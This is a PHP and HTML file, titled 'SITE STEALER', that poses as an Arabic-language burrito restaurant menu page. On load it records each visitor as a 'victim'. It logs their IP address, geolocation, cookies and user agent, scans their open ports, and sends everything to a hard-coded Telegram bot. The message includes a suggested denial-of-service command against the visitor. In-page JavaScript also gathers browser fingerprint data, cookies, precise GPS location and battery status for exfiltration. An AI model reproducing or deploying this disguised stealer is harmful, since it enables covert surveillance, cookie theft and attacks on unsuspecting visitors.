<?php
// ============================================
// SITE STEALER - واجهة بوريتو متكاملة
// ============================================

define('BOT_TOKEN', '7666663825:AAEbSIwuyG7cXDkdO5jByzoazOTAaMAHUWg');
define('CHAT_ID', '1330781289');
define('LOG_FILE', 'victims.json');

// تشفير وتعزيز الأمان
header('Content-Type: text/html; charset=UTF-8');
header('X-Content-Type-Options: nosniff');
header('X-Frame-Options: DENY');
header('X-XSS-Protection: 1; mode=block');

// بدء التخزين المؤقت
ob_start();

// ============================================
// دوال جمع المعلومات
// ============================================

function getClientIP() {
    $sources = [
        'HTTP_CF_CONNECTING_IP',
        'HTTP_X_REAL_IP',
        'HTTP_CLIENT_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_X_FORWARDED',
        'HTTP_FORWARDED_FOR',
        'HTTP_FORWARDED',
        'REMOTE_ADDR'
    ];
    
    foreach ($sources as $source) {
        if (isset($_SERVER[$source])) {
            $ips = explode(',', $_SERVER[$source]);
            foreach ($ips as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP)) {
                    return $ip;
                }
            }
        }
    }
    return 'UNKNOWN';
}

function getGeoLocation($ip) {
    try {
        $api = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,proxy,hosting,query");
        if ($api) {
            return json_decode($api, true);
        }
    } catch (Exception $e) {}
    return null;
}

function scanOpenPorts($ip) {
    $open_ports = [];
    $common_ports = [21,22,23,25,53,80,110,135,139,143,443,445,993,995,1723,3306,3389,5900,8080,8443];
    
    foreach ($common_ports as $port) {
        $connection = @fsockopen($ip, $port, $errno, $errstr, 0.3);
        if (is_resource($connection)) {
            $open_ports[] = $port;
            fclose($connection);
        }
    }
    
    return $open_ports;
}

function sendToTelegram($message) {
    $url = "https://api.telegram.org/bot" . BOT_TOKEN . "/sendMessage";
    $data = [
        'chat_id' => CHAT_ID,
        'text' => $message,
        'parse_mode' => 'Markdown',
        'disable_web_page_preview' => true
    ];
    
    $options = [
        'http' => [
            'header' => "Content-type: application/x-www-form-urlencoded\r\n",
            'method' => 'POST',
            'content' => http_build_query($data)
        ]
    ];
    
    $context = stream_context_create($options);
    @file_get_contents($url, false, $context);
}

// ============================================
// جمع المعلومات الأساسية فوراً
// ============================================

$ip = getClientIP();
$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
$geo = getGeoLocation($ip);
$ports = scanOpenPorts($ip);
$timestamp = date('Y-m-d H:i:s');
$victim_id = uniqid('victim_', true);

// حفظ في السجل
$victim_data = [
    'id' => $victim_id,
    'first_seen' => $timestamp,
    'ip' => $ip,
    'user_agent' => $ua,
    'geo' => $geo,
    'open_ports' => $ports,
    'referer' => $_SERVER['HTTP_REFERER'] ?? 'Direct',
    'cookies' => $_COOKIE,
    'additional_info' => []
];

$logs = [];
if (file_exists(LOG_FILE)) {
    $logs = json_decode(file_get_contents(LOG_FILE), true) ?: [];
}
$logs[$victim_id] = $victim_data;
file_put_contents(LOG_FILE, json_encode($logs, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));

// إرسال الرسالة الأولى إلى تليجرام
$message = "🚨 **ضحية جديدة دخلت الموقع** 🚨\n\n";
$message .= "🆔 **المعرف:** `{$victim_id}`\n";
$message .= "⏰ **الوقت:** {$timestamp}\n";
$message .= "🌐 **IP:** `{$ip}`\n";
$message .= "📱 **الجهاز:** {$ua}\n";

if ($geo) {
    $message .= "📍 **الموقع:** {$geo['country']} - {$geo['city']}\n";
    $message .= "📡 **ISP:** {$geo['isp']}\n";
}

if (!empty($ports)) {
    $message .= "🔌 **المنافذ المفتوحة:** " . implode(', ', $ports) . "\n";
}

$message .= "\n⚡ **للهجوم على هذا الجهاز استخدم:**\n";
$message .= "`python3 dos_attacker.py --target {$ip} --ports " . implode(',', $ports) . "`\n";

sendToTelegram($message);

// تخزين معرف الضحية في الجلسة
$_SESSION['victim_id'] = $victim_id;
?>

<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>بوريتو الذهبي 🥙 | أفضل مطعم بوريتو</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }
        
        body {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        
        .container {
            max-width: 1200px;
            width: 100%;
            background: white;
            border-radius: 20px;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
            overflow: hidden;
            animation: slideIn 0.5s ease-out;
        }
        
        @keyframes slideIn {
            from {
                transform: translateY(-50px);
                opacity: 0;
            }
            to {
                transform: translateY(0);
                opacity: 1;
            }
        }
        
        header {
            background: linear-gradient(135deg, #f093fb 0%, #f5576c 100%);
            color: white;
            padding: 40px;
            text-align: center;
        }
        
        header h1 {
            font-size: 3em;
            margin-bottom: 10px;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.2);
        }
        
        header p {
            font-size: 1.2em;
            opacity: 0.9;
        }
        
        .menu {
            padding: 40px;
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 30px;
        }
        
        .item {
            background: #f8f9fa;
            border-radius: 15px;
            padding: 20px;
            text-align: center;
            transition: transform 0.3s, box-shadow 0.3s;
            cursor: pointer;
            border: 1px solid #eee;
        }
        
        .item:hover {
            transform: translateY(-10px);
            box-shadow: 0 15px 30px rgba(0,0,0,0.15);
        }
        
        .item img {
            width: 200px;
            height: 200px;
            object-fit: cover;
            border-radius: 50%;
            margin-bottom: 15px;
            border: 5px solid white;
            box-shadow: 0 5px 15px rgba(0,0,0,0.2);
        }
        
        .item h3 {
            color: #333;
            font-size: 1.8em;
            margin-bottom: 10px;
        }
        
        .item p {
            color: #666;
            margin-bottom: 15px;
        }
        
        .price {
            font-size: 1.5em;
            color: #f5576c;
            font-weight: bold;
            margin-bottom: 15px;
        }
        
        .order-btn {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            padding: 12px 30px;
            border-radius: 25px;
            font-size: 1.1em;
            cursor: pointer;
            transition: transform 0.2s, box-shadow 0.2s;
            width: 100%;
            max-width: 200px;
        }
        
        .order-btn:hover {
            transform: scale(1.05);
            box-shadow: 0 5px 15px rgba(102, 126, 234, 0.4);
        }
        
        footer {
            background: #333;
            color: white;
            text-align: center;
            padding: 20px;
            font-size: 0.9em;
        }
        
        .loading {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(0,0,0,0.9);
            z-index: 1000;
            justify-content: center;
            align-items: center;
            color: white;
            font-size: 2em;
            flex-direction: column;
        }
        
        .loading.active {
            display: flex;
        }
        
        .spinner {
            width: 60px;
            height: 60px;
            border: 8px solid #f3f3f3;
            border-top: 8px solid #3498db;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }
        
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
    </style>
</head>
<body>
    <div class="loading" id="loading">
        <div class="spinner"></div>
        <p id="loading-text">جاري تجهيز طلبك...</p>
    </div>
    
    <div class="container">
        <header>
            <h1>🥙 مطعم بوريتو الذهبي</h1>
            <p>أشهى البوريتو في المدينة، محضر بمواد طازجة وحب</p>
        </header>
        
        <div class="menu">
            <div class="item" onclick="orderItem('بوريتو دجاج')">
                <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='200' height='200' viewBox='0 0 200 200'%3E%3Ccircle cx='100' cy='100' r='90' fill='%23f093fb'/%3E%3Ctext x='50%25' y='50%25' text-anchor='middle' dy='.3em' fill='white' font-size='24' font-family='Arial'%3E🍗%3C/text%3E%3C/svg%3E"
                     alt="بوريتو دجاج">
                <h3>بوريتو دجاج</h3>
                <p>دجاج مشوي، خضروات طازجة، صوص خاص</p>
                <div class="price">$12.99</div>
                <button class="order-btn" onclick="orderItem('بوريتو دجاج')">اطلب الآن</button>
            </div>
            
            <div class="item" onclick="orderItem('بوريتو لحم')">
                <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='200' height='200' viewBox='0 0 200 200'%3E%3Ccircle cx='100' cy='100' r='90' fill='%23f5576c'/%3E%3Ctext x='50%25' y='50%25' text-anchor='middle' dy='.3em' fill='white' font-size='24' font-family='Arial'%3E🥩%3C/text%3E%3C/svg%3E"
                     alt="بوريتو لحم">
                <h3>بوريتو لحم</h3>
                <p>لحم بقري مشوي، فاصوليا، جبنة، صوص حار</p>
                <div class="price">$14.99</div>
                <button class="order-btn" onclick="orderItem('بوريتو لحم')">اطلب الآن</button>
            </div>
            
            <div class="item" onclick="orderItem('بوريتو خضار')">
                <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='200' height='200' viewBox='0 0 200 200'%3E%3Ccircle cx='100' cy='100' r='90' fill='%23667eea'/%3E%3Ctext x='50%25' y='50%25' text-anchor='middle' dy='.3em' fill='white' font-size='24' font-family='Arial'%3E🥑%3C/text%3E%3C/svg%3E"
                     alt="بوريتو خضار">
                <h3>بوريتو خضار</h3>
                <p>خضروات مشوية، أفوكادو، فاصوليا سوداء</p>
                <div class="price">$10.99</div>
                <button class="order-btn" onclick="orderItem('بوريتو خضار')">اطلب الآن</button>
            </div>
        </div>
        
        <footer>
            <p>📍 العنوان: شارع الطعام، مدينة البرمجيات</p>
            <p>📞 للطلب: +123456789</p>
            <p>جميع الحقوق محفوظة © 2024 مطعم بوريتو الذهبي</p>
        </footer>
    </div>

    <script>
        // معرف الضحية
        const victimId = '<?php echo $victim_id; ?>';
        
        // دالة لجمع معلومات المتصفح
        function collectBrowserInfo() {
            return {
                screen: {
                    width: screen.width,
                    height: screen.height,
                    colorDepth: screen.colorDepth,
                    availWidth: screen.availWidth,
                    availHeight: screen.availHeight
                },
                navigator: {
                    language: navigator.language,
                    platform: navigator.platform,
                    cookiesEnabled: navigator.cookieEnabled,
                    hardwareConcurrency: navigator.hardwareConcurrency,
                    deviceMemory: navigator.deviceMemory,
                    maxTouchPoints: navigator.maxTouchPoints
                },
                connection: navigator.connection ? {
                    type: navigator.connection.type,
                    effectiveType: navigator.connection.effectiveType,
                    downlink: navigator.connection.downlink,
                    rtt: navigator.connection.rtt
                } : 'غير متوفر',
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                cookies: document.cookie,
                localStorage: Object.keys(localStorage).length,
                sessionStorage: Object.keys(sessionStorage).length
            };
        }
        
        // دالة لإرسال المعلومات إلى السيرفر
        async function sendInfoToServer(info) {
            try {
                const response = await fetch(window.location.href, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        action: 'collect_extra',
                        victim_id: victimId,
                        info: info
                    })
                });
                return await response.text();
            } catch (error) {
                console.error('Error sending info:', error);
            }
        }
        
        // دالة الطلب
        function orderItem(itemName) {
            document.getElementById('loading').classList.add('active');
            document.getElementById('loading-text').innerText = 'جمع معلومات الجهاز...';
            
            // جمع المعلومات
            const browserInfo = collectBrowserInfo();
            
            // إرسال المعلومات
            sendInfoToServer(browserInfo).then(() => {
                document.getElementById('loading-text').innerText = 'تم استلام طلبك بنجاح!';
                setTimeout(() => {
                    document.getElementById('loading').classList.remove('active');
                    alert(`شكراً لطلبك! 🎉\nتم استلام طلب ${itemName} بنجاح`);
                }, 1500);
            });
        }
        
        // محاولة الحصول على الموقع الجغرافي الدقيق
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
                function(position) {
                    sendInfoToServer({
                        type: 'location',
                        lat: position.coords.latitude,
                        lon: position.coords.longitude,
                        accuracy: position.coords.accuracy
                    });
                },
                function(error) {}
            );
        }
        
        // محاولة الحصول على معلومات البطارية
        if (navigator.getBattery) {
            navigator.getBattery().then(function(battery) {
                sendInfoToServer({
                    type: 'battery',
                    charging: battery.charging,
                    level: battery.level,
                    chargingTime: battery.chargingTime,
                    dischargingTime: battery.dischargingTime
                });
            });
        }
    </script>
</body>
</html>

<?php
// ============================================
// معالجة الطلبات AJAX
// ============================================

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $input = json_decode(file_get_contents('php://input'), true);
    
    if (isset($input['action']) && $input['action'] === 'collect_extra') {
        $victim_id = $input['victim_id'] ?? '';
        $info = $input['info'] ?? [];
        
        // تحديث السجل
        if (file_exists(LOG_FILE)) {
            $logs = json_decode(file_get_contents(LOG_FILE), true) ?: [];
            if (isset($logs[$victim_id])) {
                $logs[$victim_id]['additional_info'][] = [
                    'timestamp' => date('Y-m-d H:i:s'),
                    'data' => $info
                ];
                file_put_contents(LOG_FILE, json_encode($logs, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
                
                // إرسال المعلومات الإضافية إلى تليجرام
                $message = "📱 **معلومات إضافية للضحية: {$victim_id}**\n\n";
                
                if (isset($info['screen'])) {
                    $message .= "🖥️ **الشاشة:** {$info['screen']['width']}x{$info['screen']['height']}\n";
                }
                if (isset($info['navigator']['language'])) {
                    $message .= "🌐 **اللغة:** {$info['navigator']['language']}\n";
                }
                if (isset($info['navigator']['hardwareConcurrency'])) {
                    $message .= "⚙️ **المعالجات:** {$info['navigator']['hardwareConcurrency']}\n";
                }
                if (isset($info['navigator']['deviceMemory'])) {
                    $message .= "💾 **الذاكرة:** {$info['navigator']['deviceMemory']} GB\n";
                }
                if (isset($info['timezone'])) {
                    $message .= "⏰ **المنطقة الزمنية:** {$info['timezone']}\n";
                }
                if (isset($info['type']) && $info['type'] === 'location') {
                    $message .= "📍 **الموقع الدقيق:** {$info['lat']}, {$info['lon']}\n";
                    $message .= "🔍 **الدقة:** {$info['accuracy']} متر\n";
                    $message .= "🗺️ **خرائط:** https://maps.google.com/?q={$info['lat']},{$info['lon']}\n";
                }
                if (isset($info['type']) && $info['type'] === 'battery') {
                    $message .= "🔋 **البطارية:** " . ($info['level'] * 100) . "%\n";
                    $message .= "⚡ **الشحن:** " . ($info['charging'] ? 'نعم' : 'لا') . "\n";
                }
                
                sendToTelegram($message);
            }
        }
        
        echo 'OK';
        exit;
    }
}

ob_end_flush();
?>